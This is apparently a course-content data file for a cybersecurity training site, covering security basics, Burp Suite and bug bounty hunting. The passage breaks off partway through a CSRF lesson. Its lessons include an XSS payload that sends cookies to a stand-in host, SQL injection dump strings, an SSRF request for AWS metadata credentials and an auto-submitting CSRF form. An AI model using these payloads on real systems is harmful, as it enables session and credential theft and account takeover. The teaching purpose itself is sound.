import type { Course, LBlock } from './types'
import { chapterA } from './modules-a'
import { chapterB } from './modules-b'
import { chapterC } from './modules-c'
import { DEEP } from './deepdive'
import { BOOST_A } from './boost-a'
import { BOOST_B } from './boost-b'
import { BOOST_C } from './boost-c'
import { linuxCourse } from './linux'
import { netCourse } from './net'

const cover = (id: string) => `https://images.unsplash.com/photo-${id}?w=900&h=560&fit=crop&auto=format`

/* ================================================================
   COURSE 1 — CYBERSECURITY: INTRODUCTION
================================================================ */
const cyberIntro: Course = {
  id: 'cyber-intro',
  title: 'Cybersecurity: The Introduction',
  tagline: 'Zero prior knowledge required. Build the mental model every hacker and defender shares.',
  level: 'Beginner',
  color: '#39ff88',
  icon: 'shield',
  cover: cover('1550751827-4bd374c3f58b'),
  hero: 'https://images.unsplash.com/photo-1526374965328-7f61d4dc18c5?w=1400&h=600&fit=crop&auto=format',
  outcomes: [
    'Explain the CIA triad and threat modelling in plain English',
    'Understand how the web actually works (HTTP, DNS, TLS)',
    'Recognise the top attack classes and how they map to defences',
    'Set up a safe home lab to practise legally',
  ],
  chapters: [
    {
      title: '01 · Foundations',
      lessons: [
        {
          id: 'what-is-security', title: 'What "security" actually means', mins: 8, icon: 'shield',
          blocks: [
            { t: 'p', v: 'Security is not a product you buy — it is a property of a system: the confidence that it does what it should and nothing it should not, even when someone actively tries to make it misbehave.' },
            { t: 'h', v: 'The CIA triad' },
            { t: 'p', v: 'Almost every security decision maps to one of three goals. Learn these once and you will see them everywhere.' },
            { t: 'visual', id: 'cia-triad', caption: 'Confidentiality, Integrity, Availability — the three pillars.' },
            { t: 'cards', v: [
              { icon: 'lock', title: 'Confidentiality', v: 'Only the right people can read the data. Broken by leaks, weak crypto, and access-control bugs.' },
              { icon: 'shield', title: 'Integrity', v: 'Data is not tampered with. Broken by injection, request forgery, and supply-chain attacks.' },
              { icon: 'zap', title: 'Availability', v: 'The service stays up. Broken by DoS, ransomware, and misconfiguration.' },
            ] },
            { t: 'note', kind: 'tip', v: 'When you find a bug, always ask: which pillar does it break, and how badly? That question is the seed of a severity rating.' },
            { t: 'quiz', q: 'An attacker reads another user\'s private messages via a broken API. Which pillar is broken?', options: ['Availability', 'Confidentiality', 'Integrity'], answer: 1, why: 'They read data they should not — that is a confidentiality failure.' },
          ],
        },
        {
          id: 'threat-modelling', title: 'Think like an attacker: threat modelling', mins: 10, icon: 'crosshair',
          blocks: [
            { t: 'p', v: 'Before you attack or defend anything, you model it. Threat modelling is just four questions asked honestly.' },
            { t: 'steps', v: [
              { title: 'What are we building?', v: 'Draw the system. Data flows, trust boundaries, and where users cross them.' },
              { title: 'What can go wrong?', v: 'Walk each boundary. Use STRIDE: Spoofing, Tampering, Repudiation, Info-disclosure, DoS, Elevation.' },
              { title: 'What are we doing about it?', v: 'For each realistic threat, pick a mitigation — or accept the risk on purpose.' },
              { title: 'Did we do a good job?', v: 'Test the mitigations. Re-model when the system changes.' },
            ] },
            { t: 'visual', id: 'kill-chain', caption: 'The Cyber Kill Chain — how a real intrusion unfolds, stage by stage.' },
            { t: 'note', kind: 'info', v: 'Attackers do not need every stage to succeed — defenders only need to break one link to stop them.' },
          ],
        },
      ],
    },
    {
      title: '02 · How the web works',
      lessons: [
        {
          id: 'web-lifecycle', title: 'From URL to pixels: DNS, TLS & HTTP', mins: 14, icon: 'globe',
          blocks: [
            { t: 'p', v: 'Every time you press Enter on a URL, your browser orchestrates four distinct protocols before a single pixel paints on screen: DNS resolution, a TCP handshake, TLS encryption, and an HTTP request/response exchange.' },
            { t: 'img', id: 'web:request-flow', caption: 'Animated browser-to-server lifecycle: DNS lookup → TCP + TLS 1.3 handshake → HTTP/2 request → DOM render.' },
            { t: 'img', id: 'net:dns-lookup', caption: 'Under the hood of DNS: recursive resolver querying root, TLD, and authoritative nameservers.' },
            { t: 'term', title: 'End-to-end web trace (curl -v)', lines: [
              { k: 'cmd', v: 'curl -Iv https://hackersarena.space' },
              { k: 'out', v: '* Resolving hackersarena.space → 104.21.x.x' },
              { k: 'ok', v: '* TLSv1.3 (IN), TLS handshake, Finished (1)' },
              { k: 'out', v: '> GET / HTTP/2 | Host: hackersarena.space' },
              { k: 'ok', v: '< HTTP/2 200 OK | content-type: text/html' },
            ] },
            { t: 'quiz', q: 'Which step happens first when your browser visits a brand-new domain name?', options: ['TLS certificate verification', 'HTTP GET request', 'DNS resolution to an IP address'], answer: 2, why: 'The browser cannot open a TCP socket or send HTTP until DNS resolves the domain name into an IP address.' },
          ],
        },
        {
          id: 'http-basics', title: 'HTTP, requests, methods & status codes', mins: 13, icon: 'code',
          blocks: [
            { t: 'p', v: 'The web runs on HTTP: your browser sends a request, a server sends a response. Every web bug you will ever find lives inside these two messages.' },
            { t: 'img', id: 'net:http-anatomy', caption: 'Full anatomy of an HTTP request and response — every header and body field.' },
            { t: 'visual', id: 'http-anatomy', caption: 'Live highlight: method, host, cookie, and JSON payload.' },
            { t: 'visual', id: 'http-verbs', caption: 'HTTP methods (GET, POST, PUT, DELETE) and what security checks each expects.' },
            { t: 'h', v: 'The parts that matter to a hacker' },
            { t: 'list', v: [
              'Method (GET/POST/PUT/DELETE) — the verb. Changing it can bypass checks.',
              'Path & query — /account?id=1337 — often where IDOR hides.',
              'Headers — Cookie, Authorization, Host — identity and routing live here.',
              'Body — JSON or form data — where injection payloads go.',
            ] },
            { t: 'code', lang: 'http', v: 'GET /api/v2/account?id=1337 HTTP/2\nHost: bank.example\nCookie: session=eyJhbGciOiJIUzI1Ni...\nUser-Agent: Mozilla/5.0\n\n(response)\nHTTP/2 200 OK\nContent-Type: application/json\n\n{ "id": 1337, "balance": 4200 }' },
            { t: 'note', kind: 'tip', v: 'Try changing id=1337 to id=1338. If you see someone else\'s balance, you just found an IDOR — the most common bug in bug bounty.' },
          ],
        },
        {
          id: 'dns-tls', title: 'DNS, TLS & the padlock', mins: 12, icon: 'lock',
          blocks: [
            { t: 'p', v: 'DNS turns names (target.tld) into IP addresses. TLS wraps HTTP in encryption so nobody on the wire can read or change it — that is the padlock in your address bar.' },
            { t: 'img', id: 'net:tls-handshake', caption: 'Animated TLS 1.3 handshake: ClientHello, ServerHello, certificate proof, and encrypted session keys.' },
            { t: 'img', id: 'net:tls-chain', caption: 'Certificate trust chain: Root CA → Intermediate CA → Leaf domain certificate.' },
            { t: 'img', id: 'net:dns-hierarchy', caption: 'The global DNS tree: Root (.) → TLD (.space, .com) → Authoritative NS.' },
            { t: 'cards', v: [
              { icon: 'globe', title: 'DNS', v: 'The phone book of the internet. Subdomain enumeration lives here — the start of recon.' },
              { icon: 'lock', title: 'TLS', v: 'Confidentiality + integrity in transit. Misconfigured TLS is a finding on its own.' },
              { icon: 'key', title: 'Certificates', v: 'Prove you are talking to the real server. Certificate Transparency logs leak subdomains.' },
            ] },
            { t: 'note', kind: 'info', v: 'The padlock means the connection is encrypted — NOT that the site is safe. Phishing sites use HTTPS too.' },
          ],
        },
        {
          id: 'cookies-sop-cors', title: 'Browser trust: Cookies, SOP & CORS', mins: 14, icon: 'shield',
          blocks: [
            { t: 'p', v: 'Why can’t a random malicious website read your Gmail inbox when you open it in another tab? The answer is the Same-Origin Policy (SOP) — and understanding where SOP stops is the key to XSS, CORS misconfigs, and CSRF.' },
            { t: 'img', id: 'web:cookies-sop-cors', caption: 'Same-Origin Policy (scheme + host + port), Cookie flags (HttpOnly, Secure, SameSite), and CORS vs CSRF.' },
            { t: 'table', head: ['Mechanism', 'Protects against', 'Common bug when misconfigured'], rows: [
              ['Same-Origin Policy', 'Cross-origin JS reading private responses', 'Bypassed by XSS or broken CORS headers'],
              ['HttpOnly cookie', 'JS reading session cookies via document.cookie', 'Missing HttpOnly turns XSS into instant token theft'],
              ['SameSite=Lax/Strict', 'Cross-site forms/subrequests carrying cookies', 'SameSite=None or state-changing GET routes enable CSRF'],
              ['CORS Allow-Origin', 'Controlled cross-origin API reads', 'Reflecting arbitrary Origin + Allow-Credentials: true'],
            ] },
            { t: 'quiz', q: 'Which two URLs share the exact same browser Origin as https://app.target.tld ?', options: ['http://app.target.tld', 'https://app.target.tld/settings', 'https://api.target.tld'], answer: 1, why: 'Origin requires matching scheme (https), host (app.target.tld), AND port (443). Only the path can differ.' },
          ],
        },
      ],
    },
    {
      title: '03 · The attack landscape',
      lessons: [
        {
          id: 'attack-classes', title: 'The bugs you\'ll meet everywhere', mins: 11, icon: 'bug',
          blocks: [
            { t: 'p', v: 'You do not need to memorise 300 bug types. Master these six and you cover the vast majority of real-world findings.' },
            { t: 'cards', v: [
              { icon: 'code', title: 'Injection (SQLi, cmd)', v: 'Untrusted input becomes code. Impact: full data theft or server takeover.' },
              { icon: 'fire', title: 'XSS', v: 'Your script runs in a victim\'s browser. Impact: session theft, defacement.' },
              { icon: 'key', title: 'Broken Access Control', v: 'IDOR / privilege escalation. Impact: read/act as anyone.' },
              { icon: 'server', title: 'SSRF', v: 'Make the server request internal systems. Impact: cloud metadata → keys.' },
              { icon: 'lock', title: 'Auth flaws', v: 'Weak resets, JWT bugs, MFA bypass. Impact: account takeover.' },
              { icon: 'layers', title: 'Misconfiguration', v: 'Open buckets, default creds, verbose errors. Impact: varies, often huge.' },
            ] },
            { t: 'visual', id: 'severity-scale', caption: 'CVSS severity bands — how the industry ranks impact.' },
          ],
        },
        {
          id: 'home-lab', title: 'Build a safe, legal home lab', mins: 10, icon: 'terminal',
          blocks: [
            { t: 'p', v: 'You must never test systems you do not own or have written permission for. So we build our own targets. This is how everyone starts.' },
            { t: 'steps', v: [
              { title: 'Get a Linux box', v: 'Kali or Parrot in a VM (VirtualBox/VMware). It ships with the tools pre-installed.' },
              { title: 'Add deliberately-vulnerable targets', v: 'OWASP Juice Shop, DVWA, or PortSwigger Web Security Academy (free, browser-based).' },
              { title: 'Practise on platforms', v: 'TryHackMe for guided rooms, Hack The Box for realistic machines.' },
            ] },
            { t: 'code', lang: 'bash', v: '# Spin up OWASP Juice Shop in seconds\ndocker run -d -p 3000:3000 bkimminich/juice-shop\n# now browse http://localhost:3000 and start hacking (legally!)' },
            { t: 'note', kind: 'warn', v: 'Unauthorised testing is a crime in most countries. Labs and bug bounty scopes exist so you can practise the exact same skills legally.' },
            { t: 'quiz', q: 'Which of these are you allowed to test freely?', options: ['Any website with a login form', 'Your own OWASP Juice Shop container', 'A company because it "looks insecure"'], answer: 1, why: 'You own the container. Everything else needs explicit authorisation or an in-scope bug bounty program.' },
          ],
        },
      ],
    },
  ],
}

/* ================================================================
   COURSE 2 — BURP SUITE A→Z
================================================================ */
const burp: Course = {
  id: 'burp-suite',
  title: 'Burp Suite, A → Z',
  tagline: 'The complete, visual guide to the web hacker\'s primary weapon. From install to advanced automation.',
  level: 'Zero → Hero',
  color: '#37d6ff',
  icon: 'crosshair',
  cover: cover('1518770660439-4636190af475'),
  hero: 'https://images.unsplash.com/photo-1555949963-aa79dcee981c?w=1400&h=600&fit=crop&auto=format',
  outcomes: [
    'Install Burp and intercept HTTPS traffic cleanly',
    'Master Proxy, Repeater, Intruder, Decoder & Comparer',
    'Use Collaborator to find blind, out-of-band bugs',
    'Extend Burp with BApps and drive a real testing workflow',
  ],
  chapters: [
    {
      title: '01 · Setup',
      lessons: [
        {
          id: 'install', title: 'Install & first launch', mins: 7, icon: 'terminal',
          blocks: [
            { t: 'p', v: 'Burp Suite comes in Community (free) and Professional editions. Community is enough to learn everything here — Intruder is just rate-limited.' },
            { t: 'steps', v: [
              { title: 'Download', v: 'Grab Burp from portswigger.net (or use the copy pre-installed on Kali).' },
              { title: 'Pick a temporary project', v: 'Community can only use temporary projects. Pro can save.' },
              { title: 'Use default config', v: 'Loads the built-in Chromium browser, already wired to the proxy.' },
            ] },
            { t: 'note', kind: 'tip', v: 'The built-in browser is the fastest way to start — it trusts Burp\'s CA automatically, so no certificate setup needed.' },
          ],
        },
        {
          id: 'proxy-setup', title: 'The proxy & the CA certificate', mins: 11, icon: 'network',
          blocks: [
            { t: 'p', v: 'Burp sits between your browser and the server. To read HTTPS it must decrypt traffic, which means your browser has to trust Burp\'s Certificate Authority.' },
            { t: 'visual', id: 'proxy-intercept', caption: 'Burp as a man-in-the-middle: intercept, modify, and replay every request.' },
            { t: 'h', v: 'Trusting the CA (external browser)' },
            { t: 'code', lang: 'bash', v: '# 1. With proxy set to 127.0.0.1:8080, visit http://burp\n# 2. Download "CA Certificate" (cacert.der)\n# 3. Import it as a trusted root:\nopenssl x509 -inform der -in cacert.der -out burp.crt\nsudo cp burp.crt /usr/local/share/ca-certificates/\nsudo update-ca-certificates' },
            { t: 'note', kind: 'warn', v: 'Only import Burp\'s CA into a browser/profile you use for testing. It lets Burp decrypt ALL your HTTPS traffic.' },
          ],
        },
        {
          id: 'scope', title: 'Target & Scope: staying sane', mins: 8, icon: 'target',
          blocks: [
            { t: 'p', v: 'The internet is noisy. Scope tells Burp which hosts you care about so HTTP history, alerts, and scans only cover your target.' },
            { t: 'steps', v: [
              { title: 'Open Target → Scope', v: 'Add your target host with "Include in scope".' },
              { title: 'Turn on scope filtering', v: 'Proxy → HTTP history → filter → "Show only in-scope items".' },
              { title: 'Drop out-of-scope traffic', v: 'Optional: stop logging analytics/CDN noise entirely.' },
            ] },
            { t: 'note', kind: 'tip', v: 'Use advanced scope with a regex on the host to catch every subdomain of a program at once: .*\\.target\\.tld$' },
          ],
        },
      ],
    },
    {
      title: '02 · The core tools',
      lessons: [
        {
          id: 'proxy-tool', title: 'Proxy: intercept & history', mins: 10, icon: 'eye',
          blocks: [
            { t: 'p', v: 'The Proxy tab is home base. "Intercept" pauses requests so you can edit them before they leave; "HTTP history" is a searchable log of everything that has passed through.' },
            { t: 'list', v: [
              'Intercept is off by default — turn it on only when you want to catch a specific request.',
              'Right-click any request → "Send to Repeater/Intruder" (Ctrl+R / Ctrl+I).',
              'Use the search & filter bar in HTTP history relentlessly.',
            ] },
            { t: 'note', kind: 'tip', v: 'Most hunters leave Intercept OFF and browse the app normally, then mine HTTP history afterwards. Less friction, full coverage.' },
          ],
        },
        {
          id: 'repeater', title: 'Repeater: manual testing', mins: 12, icon: 'code',
          blocks: [
            { t: 'p', v: 'Repeater is where you live. Send a request, tweak it, resend it, read the response — as many times as you like. Every access-control and logic bug is found here.' },
            { t: 'visual', id: 'burp-workflow', caption: 'The daily loop: Target → Proxy → Repeater → Intruder → Report.' },
            { t: 'code', lang: 'http', v: 'GET /api/v2/invoices/10432 HTTP/2\nHost: shop.target.tld\nCookie: session=eyJhbGciOi...\n\n# Change 10432 → 10431 and resend.\n# Different customer\'s invoice returned? → IDOR (Critical).' },
            { t: 'note', kind: 'tip', v: 'Ctrl+Shift+U / Ctrl+Shift+B decode & encode selections inline. Learn the Repeater shortcuts — they compound.' },
            { t: 'quiz', q: 'What is Repeater best suited for?', options: ['Sending thousands of automated payloads', 'Carefully editing and resending single requests', 'Decoding base64'], answer: 1, why: 'Repeater is for precise, manual, one-at-a-time testing. Bulk fuzzing is Intruder\'s job.' },
          ],
        },
        {
          id: 'intruder', title: 'Intruder: automated fuzzing', mins: 14, icon: 'zap',
          blocks: [
            { t: 'p', v: 'Intruder automates sending many requests with varying payloads — for brute force, fuzzing, and enumeration. You mark positions, choose an attack type, and load a payload list.' },
            { t: 'visual', id: 'intruder-positions', caption: 'Payload positions marked with § — Intruder substitutes each payload here.' },
            { t: 'h', v: 'The four attack types' },
            { t: 'table', head: ['Type', 'Positions', 'Use for'], rows: [
              ['Sniper', '1 at a time', 'Fuzzing a single parameter'],
              ['Battering ram', 'Same payload in all', 'Same value in many spots'],
              ['Pitchfork', 'Parallel lists', 'user[i] + pass[i] pairs'],
              ['Cluster bomb', 'Every combination', 'user × pass brute force'],
            ] },
            { t: 'note', kind: 'warn', v: 'Community Edition throttles Intruder heavily. It still works for learning — just slowly. Respect program rate limits regardless.' },
          ],
        },
        {
          id: 'decoder-comparer', title: 'Decoder, Comparer & Sequencer', mins: 9, icon: 'layers',
          blocks: [
            { t: 'p', v: 'The support tools. Decoder transforms data (base64, URL, hex, hashes). Comparer diffs two responses byte-by-byte. Sequencer measures the randomness of session tokens.' },
            { t: 'cards', v: [
              { icon: 'code', title: 'Decoder', v: 'Chain encodings: URL-decode → base64-decode → gunzip, all in one pane.' },
              { icon: 'layers', title: 'Comparer', v: 'Spot the one changed byte between a valid and invalid login response.' },
              { icon: 'key', title: 'Sequencer', v: 'Capture 20k tokens and prove a session ID is predictable.' },
            ] },
          ],
        },
      ],
    },
    {
      title: '03 · Going pro',
      lessons: [
        {
          id: 'collaborator', title: 'Collaborator: find blind bugs', mins: 11, icon: 'server',
          blocks: [
            { t: 'p', v: 'Some bugs produce no visible response — blind SSRF, blind XXE, blind SQLi. Collaborator gives you a unique domain; if the target ever contacts it, you have proof of an out-of-band interaction.' },
            { t: 'visual', id: 'ssrf-flow', caption: 'Blind SSRF: the server reaches internal targets — Collaborator catches the callback.' },
            { t: 'code', lang: 'http', v: 'POST /webhook HTTP/2\nHost: target.tld\nContent-Type: application/json\n\n{ "url": "http://abc123.oastify.com" }\n\n# A DNS/HTTP hit on abc123.oastify.com = confirmed SSRF.' },
            { t: 'note', kind: 'info', v: 'Collaborator is a Pro feature, but PortSwigger runs a public server so it "just works" out of the box.' },
          ],
        },
        {
          id: 'extensions', title: 'Extensions (BApp Store) & automation', mins: 10, icon: 'fire',
          blocks: [
            { t: 'p', v: 'The BApp Store adds superpowers. A handful are near-mandatory for real testing.' },
            { t: 'list', v: [
              'Autorize — auto-detects access-control / IDOR issues by replaying with a low-priv session.',
              'Param Miner — finds hidden parameters and cache-poisoning vectors.',
              'Logger++ — a far more powerful, filterable request log.',
              'JWT Editor — decode, edit, and re-sign JSON Web Tokens.',
            ] },
            { t: 'note', kind: 'tip', v: 'Install Autorize first. Configure it with a second, lower-privileged account and it will flag most IDORs automatically as you browse.' },
          ],
        },
        {
          id: 'workflow', title: 'A real end-to-end workflow', mins: 12, icon: 'target',
          blocks: [
            { t: 'p', v: 'Let us tie it all together the way a working hunter actually operates on a new target.' },
            { t: 'steps', v: [
              { title: 'Scope it', v: 'Add the program\'s hosts to Target → Scope, enable filtering.' },
              { title: 'Map it', v: 'Browse the whole app with Intercept off. Let HTTP history + the site map fill up.' },
              { title: 'Triage', v: 'Send interesting requests (auth, IDs, file uploads, redirects) to Repeater.' },
              { title: 'Probe', v: 'Manually test in Repeater; fuzz parameters in Intruder; watch Collaborator.' },
              { title: 'Confirm & report', v: 'Reproduce cleanly, capture requests/responses, write clear impact.' },
            ] },
            { t: 'note', kind: 'tip', v: 'Great reports are 80% clarity, 20% cleverness. Save the exact requests from Burp and paste them into your report.' },
          ],
        },
      ],
    },
  ],
}

/* ================================================================
   COURSE 3 — BUG BOUNTY: ZERO TO HERO
================================================================ */
const bugbounty: Course = {
  id: 'bug-bounty',
  title: 'Bug Bounty: Zero to Hero',
  tagline: 'Every major bug class, how to find it, the tools, the techniques — and how to turn it into a paid report.',
  level: 'Zero → Hero',
  color: '#ff4d6d',
  icon: 'bug',
  cover: cover('1526374965328-7f61d4dc18c5'),
  hero: 'https://images.unsplash.com/photo-1504639725590-34d0984388bd?w=1400&h=600&fit=crop&auto=format',
  outcomes: [
    'Run a full recon pipeline from a single root domain',
    'Find & exploit XSS, SQLi, IDOR, SSRF, auth & logic bugs',
    'Know which tools and wordlists the pros actually use',
    'Write reports that get triaged fast and paid well',
  ],
  chapters: [
    {
      title: '01 · Getting started',
      lessons: [
        {
          id: 'mindset', title: 'The hunter mindset & choosing a program', mins: 9, icon: 'crosshair',
          blocks: [
            { t: 'p', v: 'Bug bounty rewards persistence over genius. The hunters who make money are the ones who read the scope carefully, pick the right target, and keep going after everyone else quits.' },
            { t: 'cards', v: [
              { icon: 'target', title: 'Read the scope', v: 'In-scope assets, out-of-scope rules, and what bugs the program will (not) pay for.' },
              { icon: 'eye', title: 'Pick wide scope', v: '*.target.tld programs give more surface for beginners than a single app.' },
              { icon: 'award', title: 'Chase depth, not volume', v: 'One well-chained critical beats fifty low-severity dupes.' },
            ] },
            { t: 'note', kind: 'warn', v: 'Testing outside the defined scope is not bug bounty — it is unauthorised access. Always stay inside the rules of engagement.' },
          ],
        },
        {
          id: 'recon', title: 'Recon: mapping the attack surface', mins: 15, icon: 'network',
          blocks: [
            { t: 'p', v: 'Recon is where bounties are won. Most hunters attack the same obvious endpoints — the money is in the assets nobody else found.' },
            { t: 'visual', id: 'recon-funnel', caption: 'The recon funnel: from root domain down to exploitable parameters.' },
            { t: 'h', v: 'A practical recon pipeline' },
            { t: 'code', lang: 'bash', v: '# 1. Subdomains\nsubfinder -d target.tld -all -o subs.txt\namass enum -passive -d target.tld >> subs.txt\n\n# 2. Which are alive?\ncat subs.txt | httpx -sc -title -tech-detect -o live.txt\n\n# 3. Crawl for endpoints & params\nkatana -list live.txt -jc -o urls.txt\ngau target.tld >> urls.txt\n\n# 4. Screenshot everything at a glance\nnuclei -l live.txt -t exposures/ -o findings.txt' },
            { t: 'note', kind: 'tip', v: 'Check Certificate Transparency (crt.sh) and GitHub for leaked subdomains and secrets before you touch a single tool.' },
          ],
        },
      ],
    },
    {
      title: '02 · The bug classes',
      lessons: [
        {
          id: 'xss', title: 'Cross-Site Scripting (XSS)', mins: 13, icon: 'fire',
          blocks: [
            { t: 'p', v: 'XSS lets your JavaScript run in someone else\'s browser session. It comes in three flavours: reflected, stored, and DOM-based.' },
            { t: 'visual', id: 'xss-flow', caption: 'Stored XSS: attacker payload is saved, then executes in every victim\'s browser.' },
            { t: 'table', head: ['Type', 'Where the payload lives', 'Impact'], rows: [
              ['Reflected', 'In the URL/response, per-request', 'Phishing, session theft (needs a click)'],
              ['Stored', 'Saved in the DB, served to all', 'Worms, mass account takeover'],
              ['DOM', 'Client-side JS sinks', 'Same, but never touches the server'],
            ] },
            { t: 'code', lang: 'html', v: '<!-- classic proofs of concept -->\n<script>alert(document.domain)</script>\n"><img src=x onerror=alert(document.cookie)>\n<svg/onload=fetch("//me.oastify.com?c="+document.cookie)>' },
            { t: 'note', kind: 'tip', v: 'Report impact, not alert boxes. "I can steal any admin\'s session cookie" pays far more than "alert(1) fires".' },
          ],
        },
        {
          id: 'sqli', title: 'SQL Injection', mins: 12, icon: 'server',
          blocks: [
            { t: 'p', v: 'When user input is concatenated into a SQL query, you can rewrite the query itself — reading, modifying, or dumping the entire database.' },
            { t: 'visual', id: 'sqli-flow', caption: 'Injected input escapes the string and becomes part of the query.' },
            { t: 'code', lang: 'sql', v: "-- detection\n' OR 1=1--\n1 AND SLEEP(5)--         -- time-based blind\n\n-- union-based dump\n' UNION SELECT username,password FROM users--" },
            { t: 'code', lang: 'bash', v: '# automate confirmation (never on out-of-scope targets)\nsqlmap -r request.txt --batch --level 3 --risk 2 --dbs' },
            { t: 'note', kind: 'warn', v: 'sqlmap is loud and can modify data. Confirm manually first, use --technique carefully, and never run it outside scope.' },
          ],
        },
        {
          id: 'idor', title: 'IDOR & Broken Access Control', mins: 12, icon: 'key',
          blocks: [
            { t: 'p', v: 'The #1 bug in modern bug bounty. The server trusts an ID from the client without checking you actually own that object.' },
            { t: 'visual', id: 'idor-flow', caption: 'Change the object ID → the server hands back another user\'s data.' },
            { t: 'steps', v: [
              { title: 'Find object references', v: 'IDs in URLs, JSON bodies, headers — numeric, UUID, or base64.' },
              { title: 'Create two accounts', v: 'Grab an object ID from account A, request it as account B.' },
              { title: 'Escalate', v: 'Try reading, then editing, then deleting. Try admin-only actions.' },
            ] },
            { t: 'note', kind: 'tip', v: 'Burp\'s Autorize extension automates this: browse as a high-priv user, and it replays every request as a low-priv one, flagging what still succeeds.' },
            { t: 'quiz', q: 'Best way to confirm an IDOR is real?', options: ['Guess random IDs while logged out', 'Access account A\'s object using account B\'s session', 'Read the JavaScript'], answer: 1, why: 'A true IDOR means a different, authenticated user can access data that is not theirs.' },
          ],
        },
        {
          id: 'ssrf', title: 'Server-Side Request Forgery (SSRF)', mins: 13, icon: 'globe',
          blocks: [
            { t: 'p', v: 'You trick the server into making requests on your behalf — reaching internal services and, on cloud hosts, the metadata endpoint that hands out credentials.' },
            { t: 'visual', id: 'ssrf-flow', caption: 'SSRF pivots from the internet into the internal network and cloud metadata.' },
            { t: 'list', v: [
              'Hunt anywhere the server fetches a URL: webhooks, PDF/image renderers, import-from-URL, previews.',
              'Cloud gold: http://169.254.169.254/latest/meta-data/ (AWS IMDSv1).',
              'Bypass filters with redirects, alternate IP encodings, and DNS rebinding.',
            ] },
            { t: 'code', lang: 'http', v: 'POST /api/import HTTP/2\nHost: target.tld\n\n{ "source": "http://169.254.169.254/latest/meta-data/iam/security-credentials/" }' },
            { t: 'note', kind: 'info', v: 'Blind SSRF (no response body) is still valuable — prove it with Burp Collaborator and demonstrate internal reachability.' },
          ],
        },
        {
          id: 'auth-logic', title: 'Auth flaws & business logic', mins: 11, icon: 'lock',
          blocks: [
            { t: 'p', v: 'The bugs scanners never find. No payload — just understanding how the app is supposed to work, then breaking that assumption.' },
            { t: 'visual', id: 'auth-vs-authz', caption: 'Authentication (who) vs Authorization (what) — most logic bugs live in the gap.' },
            { t: 'cards', v: [
              { icon: 'key', title: 'Password reset', v: 'Host header poisoning, token leakage, reusing/guessing tokens.' },
              { icon: 'zap', title: 'Race conditions', v: 'Redeem one coupon 100× in parallel; double-spend.' },
              { icon: 'award', title: 'Price/quantity tampering', v: 'Set quantity to -1, price to 0.01, or skip a payment step.' },
              { icon: 'shield', title: 'MFA bypass', v: 'Skip the 2FA step by going straight to the post-login endpoint.' },
            ] },
            { t: 'note', kind: 'tip', v: 'For logic bugs, ask "what does the developer assume I would never do?" — then do exactly that.' },
          ],
        },
      ],
    },
    {
      title: '03 · From bug to bounty',
      lessons: [
        {
          id: 'toolkit', title: 'The hunter\'s toolkit', mins: 8, icon: 'terminal',
          blocks: [
            { t: 'p', v: 'You do not need every tool — you need to know these cold.' },
            { t: 'table', head: ['Job', 'Tools'], rows: [
              ['Proxy / manual', 'Burp Suite, Caido'],
              ['Subdomains', 'subfinder, amass, crt.sh'],
              ['Probing', 'httpx, nuclei'],
              ['Content discovery', 'ffuf, feroxbuster + SecLists'],
              ['Crawling / URLs', 'katana, gau, waybackurls'],
              ['Specialised', 'sqlmap, dalfox (XSS), nuclei templates'],
            ] },
            { t: 'code', lang: 'bash', v: '# content discovery with ffuf + SecLists\nffuf -u https://target.tld/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt -mc 200,301,403 -o dirs.json' },
          ],
        },
        {
          id: 'reporting', title: 'Writing a report that gets paid', mins: 10, icon: 'book',
          blocks: [
            { t: 'p', v: 'A great bug with a bad report gets closed as "informative". A clear report is the single highest-ROI skill in bug bounty.' },
            { t: 'steps', v: [
              { title: 'Title', v: 'Bug type + location + impact. "IDOR in /invoices lets any user read all invoices".' },
              { title: 'Summary', v: 'Two sentences a triager can grasp in ten seconds.' },
              { title: 'Steps to reproduce', v: 'Numbered, exact, copy-paste requests. Assume nothing.' },
              { title: 'Impact', v: 'What can an attacker actually do? Tie it to the CIA triad and business risk.' },
              { title: 'Remediation', v: 'Short, concrete fix suggestion. Shows good faith.' },
            ] },
            { t: 'note', kind: 'tip', v: 'Include a short screen recording or annotated screenshots. Triagers reproduce faster → you get paid faster.' },
            { t: 'quiz', q: 'Your report is closed as "Informative". Most likely cause?', options: ['The triager is lazy', 'Unclear steps or unproven impact', 'You used Burp'], answer: 1, why: 'Nine times out of ten, "informative" means the impact was not demonstrated clearly. Strengthen the reproduction and impact.' },
          ],
        },
        {
          id: 'study-real', title: 'Study real disclosed reports', mins: 7, icon: 'award',
          blocks: [
            { t: 'p', v: 'The fastest way to level up is reading how the best hunters found and wrote up real bugs. We curated a section of famous public disclosures — read one every day.' },
            { t: 'list', v: [
              'reddelexc/hackerone-reports — top disclosed reports, sorted by bug type & payout.',
              'HackerOne Hacktivity — live feed of disclosed reports, filter by weakness.',
              'PortSwigger Research & pentester.land — deep technical writeups.',
            ] },
            { t: 'note', kind: 'info', v: 'Head to the "Writeups" and "Reports" sections of this site for annotated, beginner-friendly breakdowns of classic disclosures.' },
          ],
        },
      ],
    },
    {
      title: '04 · Cross-Site Request Forgery (CSRF)',
      lessons: [
        {
          id: 'csrf-mechanics', title: 'How CSRF works: ambient browser authority', mins: 13, icon: 'repeat',
          blocks: [
            { t: 'p', v: 'Cross-Site Request Forgery (CSRF) abuses the browser’s habit of automatically attaching session cookies whenever a request is sent to a domain — even if that request was triggered by a completely different malicious site.' },
            { t: 'img', id: 'csrf:attack-flow', caption: 'Step-by-step CSRF attack chain: evil.test submits a hidden form and the browser auto-attaches the victim’s session cookie.' },
            { t: 'visual', id: 'csrf-flow', caption: 'Ambient authority: the server trusts the cookie without verifying user intent.' },
            { t: 'h', v: 'Classic auto-submitting PoC (authorized lab only)' },
            { t: 'code', lang: 'html', v: '<!-- Hosted on attacker lab page (e.g. http://evil.test:8000/poc.html) -->\n<form id="csrf" action="https://bank.example/api/email" method="POST">\n  <input type="hidden" name="email" value="attacker@evil.test" />\n</form>\n<script>document.getElementById("csrf").submit();</script>' },
            { t: 'quiz', q: 'Why does a classic CSRF attack work even though the Same-Origin Policy (SOP) exists?', options: ['SOP disables HTTPS on forms', 'SOP blocks reading cross-origin responses, NOT sending cross-origin form writes', 'Cookies are shared across all domains'], answer: 1, why: 'SOP prevents evil.test from reading the response, but browsers freely send simple cross-origin POST forms with cookies attached unless defended.' },
          ],
        },
        {
          id: 'csrf-defenses', title: 'Defenses: CSRF tokens, SameSite & CORS', mins: 12, icon: 'shield',
          blocks: [
            { t: 'p', v: 'Stopping CSRF reliably requires proving the request genuinely originated inside the target app — either via an unguessable secret token, strict SameSite cookies, or custom non-simple headers.' },
